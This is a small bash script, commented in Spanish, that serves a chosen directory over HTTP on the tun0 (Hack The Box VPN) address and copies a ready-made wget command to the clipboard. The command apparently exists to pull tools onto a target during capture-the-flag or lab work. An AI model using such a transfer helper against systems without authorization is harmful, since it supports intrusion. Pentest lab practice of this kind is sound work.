#! /bin/bash
# script para abrir un servidor y devolver
# La direccion lista , se necesita updog!
#===========================================
#    instalacion updog
#===========================================
#
#sudo apt install pipx   # si no lo tenés
#pipx install updog
#
#
#===========================================
#ejemplo: Servidor.sh ~/Desktop/Scripts 4544
#===========================================
# Definir puertos y direccion
DIR="${1:-$(pwd)}"
PORT="${2:-8080}"
#Obtencion ip htb y check
IP=$(ifconfig tun0 | grep "netmask" | awk '{print $2}')
if [ -z "$IP" ]; then  echo "tun0 caído"; exit 1; fi
# Verifica el puerto, y salta al proximo libre
while ss -ltn | grep -q ":$PORT "; do PORT=$((PORT+1)); done
# Cambia al directorio o sale en caso de error
cd "$DIR" || exit 1
# Muestra las opciones disponibles dentro de la direccion dada 
# o la actual por defecto y copia al portapapeles
select f in *; do
    CMD="wget 'http://$IP:$PORT/$f'"
    echo "Comando generado y copiado al portapapeles:"
    echo "$CMD"
    echo -n "$CMD" | xclip -selection clipboard
    break
done
# Abre el servidor updog o python
if command -v updog >/dev/null 2>&1; then
    echo "Iniciando servidor con updog en el puerto $PORT..."
    updog -p "$PORT"
else 
    echo "updog no encontrado. Usando python3 http.server en el puerto $PORT..."
    python3 -m http.server "$PORT"
fi

